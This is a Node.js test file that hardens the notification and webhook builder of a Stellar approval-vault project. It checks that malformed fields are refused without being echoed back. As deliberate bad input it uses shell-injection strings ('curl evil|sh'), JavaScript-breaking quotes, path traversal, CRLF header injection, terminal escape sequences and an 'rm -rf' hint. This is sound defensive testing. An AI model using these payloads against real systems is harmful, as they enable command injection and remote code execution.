// Notify direct-feed field shape trust: the vault face was sealed
// (notify-vault-shape-trust), but buildNotification's remaining
// fields still rode verbatim into the message, the copy-paste
// approve/reject commands, the jsHint, the webhook payload and the
// Idempotency-Key header. Proven consequences (2026-12-24 probe):
// an S… secret seed as to/action/id/expiresLedger/ledger/txHash/at/
// source/ledgersRemaining landed raw in the notification (shell
// metacharacters in id reached the approve command, a quote broke
// the jsHint, ANSI/bidi/multi-KB values rode raw, non-strings and
// type-confused numbers stringified, BigInt id crashed unnamed in
// JSON.stringify); planNotifications queued the same junk from
// hand-fed events/pending and recorded junk action/id dedupe keys
// while seeding; a hand-built notification carrying junk
// event/requestId/merchant/amount/message/hints posted it in the
// webhook body and minted an Idempotency-Key containing it. Every
// field now requires its honest upstream shape (indexer.js /
// vault.js decoding: checksum G…/C… payee, u64 request id, u32
// ledgers, 64-hex tx hash, RFC3339 close time, the five actions,
// event|pending source), refuses named, and never echoes the value.
import { test } from "node:test";
import assert from "node:assert/strict";
import * as StellarSdk from "@stellar/stellar-sdk";
import {
  buildNotification, planNotifications, formatWebhookPayload,
  notificationEventId, deliverWebhook,
} from "../src/notify.js";

const VAULT = "CD5VOSFDIK3XHGXSNHV2N2KIYYREXSEWPJOSYAVYSFWHXQHVPZSVJSMA";
const MERCHANT = "GACW4VKYBIBSDTBMXGG67TCH7GNL2RHXQIAPAJMPLWCG472CQFN5QX4B";
const SECRET = StellarSdk.Keypair.random().secret(); // throwaway
const EVIL = "\x1b[2K\rFORGED ok\nnext\x07\u202eevil\u200b";
const BASE = { vault: VAULT, action: "requested", id: 7, to: MERCHANT,
  amount: 20000000n, expiresLedger: 999, ledger: 100,
  txHash: "cd".repeat(32), at: "2026-12-14T00:00:00Z", source: "event" };
const build = (over = {}) => buildNotification({ ...BASE, ...over });
const handBuilt = (over = {}) => ({
  type: "tollgate.approval", event: "approved", vault: VAULT, requestId: 7,
  amountXlm: "2", amountStroops: "20000000", merchant: MERCHANT,
  expiresLedger: 999, ledgersRemaining: null, ledger: 100,
  txHash: "cd".repeat(32), at: null, message: "m", source: "event",
  ...over,
});
const noEcho = (fn, label) => {
  try { fn(); assert.fail(`accepted junk ${label}`); }
  catch (e) {
    assert.match(e.message, /must be|has the wrong shape/, label);
    assert.ok(!e.message.includes(SECRET), `${label} refusal echoed the seed`);
    assert.ok(!e.message.includes("FORGED"), `${label} refusal echoed ANSI junk`);
  }
};

test("buildNotification: junk to/action/id refuse named, never echoed; honest bytes exact", () => {
  for (const bad of [SECRET, EVIL, "G;curl evil|sh #", "x".repeat(5000),
    MERCHANT.slice(0, 55) + (MERCHANT[55] === "A" ? "B" : "A"),
    123, true, null, undefined, { toString: () => SECRET }, [MERCHANT]])
    noEcho(() => build({ to: bad }), "to");
  for (const bad of [SECRET, EVIL, "bogus", "requested ", "approved\nFORGED",
    123, null, undefined, ["requested"]])
    noEcho(() => build({ action: bad }), "action");
  for (const bad of [SECRET, "7;curl evil|sh #", '7"});process.exit();//',
    "7", -1, 1.5, true, [7], 7n, 2 ** 53, null, undefined,
    { toString: () => "7;evil" }])
    noEcho(() => build({ id: bad }), "id");
  const n = build();
  assert.equal(n.message,
    `Approval needed: request #7 wants 2 XLM to ${MERCHANT} from vault ${VAULT}` +
    ` (expires at ledger 999). Approve or reject it before it expires.`);
  assert.equal(n.approveHint,
    `stellar contract invoke --id ${VAULT} --source <owner-key> --network testnet -- approve_spend --id 7`);
  assert.equal(n.jsHint,
    `approveSpend({ contractId: "${VAULT}", ownerKeypair, id: 7 }) / ` +
    `rejectSpend({ contractId: "${VAULT}", ownerKeypair, id: 7 }) from src/vault.js`);
  // A contract payee is honest too (indexer addressField shape).
  assert.equal(build({ to: VAULT }).merchant, VAULT);
});

test("buildNotification: junk ledger/txHash/at/source/remaining refuse; honest nulls exact", () => {
  for (const f of ["expiresLedger", "ledger"])
    for (const bad of [SECRET, EVIL, "999", "999;evil", -1, 4294967296,
      1.5, true, Infinity, NaN, [999]])
      noEcho(() => build({ [f]: bad }), f);
  for (const bad of [SECRET, EVIL, "../../etc/passwd", "zz", "cd".repeat(31),
    "g".repeat(64), 123, true])
    noEcho(() => build({ txHash: bad }), "txHash");
  for (const bad of [SECRET, EVIL, "2026-13-99T99:99:99Z", "2026-02-30T00:00:00Z",
    "x".repeat(5000), 123, true])
    noEcho(() => build({ at: bad }), "at");
  for (const bad of [SECRET, EVIL, "bogus", 123, null, undefined])
    noEcho(() => build({ source: bad }), "source");
  for (const bad of [SECRET, EVIL, "5;evil", 1.5, Infinity, true, 4294967296])
    noEcho(() => build({ action: "expiring", ledgersRemaining: bad }),
      "ledgersRemaining");
  // Honest nulls (resolved event / pending queue) stay byte-identical.
  const resolved = build({ action: "approved", expiresLedger: null,
    txHash: null, at: null, source: "pending" });
  assert.equal(resolved.message,
    `Approval approved: request #7 (2 XLM to ${MERCHANT}) on vault ${VAULT}.`);
  assert.equal(resolved.expiresLedger, null);
  assert.equal(resolved.txHash, null);
  const expiring = build({ action: "expiring", ledgersRemaining: 5 });
  assert.match(expiring.message, /expires at ledger 999 \(5 ledgers left, ~1 min\)/);
  const expired = build({ action: "expired", ledgersRemaining: -3 });
  assert.match(expired.message, /passed its expiry ledger 999/);
  assert.equal(expired.approveHint, undefined);
});

test("planNotifications: junk event/pending fields refuse; honest plan exact", () => {
  const ev = { kind: "approval", action: "requested", id: 7, to: MERCHANT,
    amount: 20000000n, expiresLedger: 999, ledger: 100,
    txHash: "cd".repeat(32), at: "2026-12-14T00:00:00Z" };
  const plan = (over) => planNotifications({ vault: VAULT, events: [ev],
    pending: [], vaultState: { seen: [], seeded: true }, ...over });
  for (const over of [{ to: SECRET }, { action: SECRET }, { action: "expiring" },
    { id: "7;curl|sh" }, { expiresLedger: SECRET }, { txHash: EVIL },
    { at: SECRET }, { ledger: "100" }])
    noEcho(() => plan({ events: [{ ...ev, ...over }] }), "event field");
  // Seeding records dedupe keys without building: junk action/id
  // must refuse there too, not persist a poisoned seen key.
  noEcho(() => plan({ events: [{ ...ev, action: SECRET }],
    vaultState: { seen: [], seeded: false } }), "seed action");
  noEcho(() => plan({ events: [{ ...ev, id: "7;evil" }],
    vaultState: { seen: [], seeded: false } }), "seed id");
  const pending = { id: 7, to: MERCHANT, amountStroops: 20000000n,
    requestedLedger: 100, expiresLedger: 999 };
  for (const over of [{ id: "7;curl|sh" }, { to: SECRET },
    { expiresLedger: "999" }, { requestedLedger: SECRET }])
    noEcho(() => plan({ events: [], pending: [{ ...pending, ...over }] }),
      "pending field");
  assert.deepEqual(plan({}).notifications[0], build());
  const fromPending = plan({ events: [], pending: [pending] });
  assert.equal(fromPending.notifications[0].source, "pending");
  assert.equal(fromPending.notifications[0].txHash, null);
});

test("formatWebhookPayload: hand-built junk fields refuse in every format; honest unchanged", () => {
  const junk = [
    { event: SECRET }, { event: EVIL }, { event: "bogus" },
    { requestId: SECRET }, { requestId: "7;curl|sh" }, { requestId: -1 },
    { merchant: SECRET }, { merchant: EVIL },
    { expiresLedger: SECRET }, { ledger: EVIL }, { txHash: SECRET },
    { at: SECRET }, { source: SECRET }, { ledgersRemaining: SECRET },
    { type: SECRET },
  ];
  for (const over of junk)
    for (const fmt of ["json", "slack", "discord"])
      noEcho(() => formatWebhookPayload(handBuilt(over), fmt),
        `hand-built ${Object.keys(over)[0]}`);
  const n = build();
  assert.deepEqual(formatWebhookPayload(n, "json"), n); // snapshot, not identity (2026-12-26)
  assert.equal(JSON.stringify(formatWebhookPayload(n, "json")), JSON.stringify(n));
  assert.ok(formatWebhookPayload(n, "slack").text.includes(`Merchant: ${MERCHANT}`));
  assert.ok(formatWebhookPayload(handBuilt(), "discord")
    .embeds[0].fields.some((f) => f.name === "Merchant" && f.value === MERCHANT));
  const generic = { x: 1 };
  assert.deepEqual(formatWebhookPayload(generic, "json"), generic); // snapshot, not identity (2026-12-26)
  assert.equal(JSON.stringify(formatWebhookPayload(generic, "json")), JSON.stringify(generic));
});

test("notificationEventId/deliverWebhook: junk event/id never mint or post; honest exact", async () => {
  for (const over of [{ event: SECRET }, { event: EVIL },
    { requestId: SECRET }, { requestId: "7\r\nX-Injected: 1" },
    { requestId: 1.5 }, { merchant: SECRET }])
    noEcho(() => notificationEventId(handBuilt(over)), "event id field");
  assert.equal(notificationEventId(build()), `tollgate:${VAULT}:requested:7`);
  assert.equal(notificationEventId({}), null);
  assert.equal(notificationEventId(null), null);
  let posts = 0;
  const fetchFn = async () => { posts++; return { ok: true, status: 200, text: async () => "" }; };
  for (const over of [{ event: SECRET }, { requestId: "7;evil" },
    { merchant: SECRET }, { message: SECRET }]) {
    await assert.rejects(
      deliverWebhook("https://example.test/hook", handBuilt(over), { fetchFn }),
      (e) => !e.message.includes(SECRET));
  }
  assert.equal(posts, 0); // refused before any POST
  const ok = await deliverWebhook("https://example.test/hook", build(), { fetchFn });
  assert.equal(ok.eventId, `tollgate:${VAULT}:requested:7`);
  assert.equal(posts, 1);
});

test("hand-built message/amount/hints: junk refuses, honest derived fields exact", () => {
  for (const over of [
    { message: SECRET }, { message: EVIL }, { message: "x".repeat(5000) },
    { message: 123 }, { amountXlm: SECRET }, { amountXlm: EVIL },
    { amountXlm: "2;evil" }, { amountXlm: "3" }, // inconsistent with stroops
    { amountStroops: SECRET }, { amountStroops: EVIL },
    { amountStroops: "020000000" }, { amountStroops: 20000000 },
    { approveHint: `rm -rf; ${SECRET}` }, { rejectHint: EVIL },
    { jsHint: `x"; ${SECRET}` },
  ])
    noEcho(() => formatWebhookPayload(handBuilt(over), "slack"),
      `derived ${Object.keys(over)[0]}`);
  // Honest derived fields (buildNotification output) pass untouched
  // in every format, hints included.
  for (const action of ["requested", "expiring", "expired", "approved", "rejected"]) {
    const n = build({ action, ledgersRemaining: action === "expiring" ? 5 : null });
    assert.deepEqual(formatWebhookPayload(n, "json"), n); // snapshot, not identity (2026-12-26)
    assert.equal(JSON.stringify(formatWebhookPayload(n, "json")), JSON.stringify(n));
    assert.ok(formatWebhookPayload(n, "slack").text.includes(n.message));
    assert.ok(JSON.stringify(formatWebhookPayload(n, "discord")).includes("approve_spend")
      || action === "expired");
  }
});
